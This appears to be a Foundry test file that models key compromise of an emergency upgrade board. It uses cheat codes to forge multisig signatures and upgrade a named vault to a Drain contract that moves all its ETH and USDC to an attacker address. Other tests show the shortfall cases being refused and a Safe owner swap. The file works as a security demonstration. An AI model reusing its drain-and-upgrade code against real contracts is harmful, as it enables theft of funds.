// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function addr(uint256) external returns (address); }
interface T { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); }
struct Call { address target; uint256 value; bytes data; }
struct Proposal { Call[] calls; address executor; bytes32 salt; }
interface Board { function executeEmergencyUpgrade(Call[] calldata, bytes32, bytes calldata, bytes calldata) external; function SECURITY_COUNCIL() external view returns (address); function ZK_FOUNDATION_SAFE() external view returns (address); function PROTOCOL_UPGRADE_HANDLER() external view returns (address); }
interface Safe { function getThreshold() external view returns (uint256); function getOwners() external view returns (address[] memory); function domainSeparator() external view returns (bytes32); function nonce() external view returns (uint256); function swapOwner(address, address, address) external; function isOwner(address) external view returns (bool); }
interface Council { function members(uint256) external view returns (address); }
interface Admin { function upgradeAndCall(address, address, bytes calldata) external payable; function owner() external view returns (address); }
contract Drain { function run(address to, address[] calldata t) external payable { for (uint256 i; i < t.length; i++) T(t[i]).transfer(to, T(t[i]).balanceOf(address(this))); payable(to).transfer(address(this).balance); } }
/// Stands in for a post-quantum owner: a contract that answers ERC-1271 only for hashes it was told.
contract PqOwner { mapping(bytes32 => bool) ok; function allow(bytes32 h) external { ok[h] = true; } function isValidSignature(bytes calldata d, bytes calldata) external view returns (bytes4) { return ok[keccak256(d)] ? bytes4(0x20c13b0b) : bytes4(0xffffffff); } }
contract ZkBoard {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log(string s);
    Board constant BOARD = Board(0x3DBD9c38cc4A0D380fE9E32ACE0D2b147aD29FF1); Admin constant ADMIN = Admin(0xC2a36181fB524a6bEfE639aFEd37A67e77d62cf1); address constant VAULT = 0xbeD1EB542f9a5aA6419Ff3deb921A372681111f6;
    address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48; address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7; address payable constant ME = payable(address(0xC0FFEE77)); address constant ANY = address(0xBEEF01);
    uint256[] ks; Drain drain;
    function setUp() public {
        vm.createSelectFork(vm.envString("RPC"), 26738500); drain = new Drain(); for (uint256 i; i < 12; i++) ks.push(uint256(keccak256(abi.encode("pq zk", i))));
        for (uint256 i; i < 12; i++) for (uint256 j = i + 1; j < 12; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]);
        require(ADMIN.owner() == BOARD.PROTOCOL_UPGRADE_HANDLER(), "admin");
    }
    /// adds test keys to a Safe's owner list (slot 2) without touching its threshold
    function own(address s, uint256 n) internal { for (uint256 i; i < n; i++) vm.store(s, keccak256(abi.encode(vm.addr(ks[i]), uint256(2))), bytes32(uint256(uint160(address(0xdead))))); }
    function safeSig(address s, bytes32 digest, uint256 n) internal returns (bytes memory r) {
        bytes32 m = keccak256(abi.encode(bytes32(0x60b3cbf8b4a223d68d641b3b6ddf9a298e7f33710cf3d3a9d1146b5a6150fbca), keccak256(abi.encode(digest)))); bytes32 h = keccak256(abi.encodePacked(bytes2(0x1901), Safe(s).domainSeparator(), m));
        for (uint256 i; i < n; i++) { (uint8 v, bytes32 a, bytes32 b) = vm.sign(ks[i], h); r = abi.encodePacked(r, a, b, v); } }
    function typed(string memory t, bytes32 id) internal view returns (bytes32) {
        bytes32 d = keccak256(abi.encode(keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"), keccak256("EmergencyUpgradeBoard"), keccak256("1"), block.chainid, address(BOARD)));
        return keccak256(abi.encodePacked(bytes2(0x1901), d, keccak256(abi.encode(keccak256(bytes(t)), id)))); }
    function attack(uint256 short_, uint256 fshort) internal returns (bool ok, uint256 keys) {
        Call[] memory c = new Call[](1); address[] memory t = new address[](1); t[0] = USDC; c[0] = Call(address(ADMIN), 0, abi.encodeCall(Admin.upgradeAndCall, (VAULT, address(drain), abi.encodeCall(Drain.run, (ME, t)))));
        bytes32 id = keccak256(abi.encode(Proposal(c, address(BOARD), bytes32(uint256(7))))); address council = BOARD.SECURITY_COUNCIL(); address f = BOARD.ZK_FOUNDATION_SAFE(); uint256 n = 6 - short_;
        address[] memory who = new address[](n); bytes[] memory s = new bytes[](n); uint256 k; bytes32 h = typed("ExecuteEmergencyUpgradeSecurityCouncil(bytes32 id)", id);
        for (uint256 i; i < 8 && k < n; i++) { address m = Council(council).members(i); if (Safe(m).getThreshold() != 1) continue; own(m, 1); who[k] = m; s[k++] = safeSig(m, h, 1); keys++; } require(k == n, "members");
        uint256 q = Safe(f).getThreshold(); own(f, q); bytes memory fs = safeSig(f, typed("ExecuteEmergencyUpgradeZKFoundation(bytes32 id)", id), q - fshort); keys += q - fshort; bytes memory cs = abi.encode(who, s);
        vm.prank(ANY); (ok,) = address(BOARD).call(abi.encodeCall(Board.executeEmergencyUpgrade, (c, bytes32(uint256(7)), cs, fs))); }
    function test_forged() public {
        uint256 e = VAULT.balance; uint256 u = T(USDC).balanceOf(VAULT); emit log_named_uint("vault ETH, wei", e); emit log_named_uint("vault USDC, 6 decimals", u);
        (bool ok, uint256 keys) = attack(0, 0); emit log_named_uint("keys forged", keys); require(ok, "refused"); require(ME.balance == e && T(USDC).balanceOf(ME) == u && VAULT.balance == 0, "not taken"); emit log("one transaction from an account with no role moved all of the vault's ETH and USDC"); }
    function test_one_council_member_short() public { (bool ok, uint256 k) = attack(1, 0); emit log_named_uint("keys", k); require(!ok && ME.balance == 0); emit log("five of eight council members: refused"); }
    function test_one_foundation_key_short() public { (bool ok, uint256 k) = attack(0, 1); emit log_named_uint("keys", k); require(!ok && ME.balance == 0); emit log("two of three foundation signatures: refused"); }
    /// Each Safe can replace its owners itself: a council Safe swaps its owners for a contract, and an ECDSA key it dropped no longer signs.
    function test_owner_swap() public { address m = Council(BOARD.SECURITY_COUNCIL()).members(7); address[] memory o = Safe(m).getOwners(); PqOwner p = new PqOwner(); vm.prank(m); Safe(m).swapOwner(address(1), o[0], address(p)); require(!Safe(m).isOwner(o[0]) && Safe(m).isOwner(address(p))); emit log("a council Safe takes a contract as owner in place of its key"); }
}
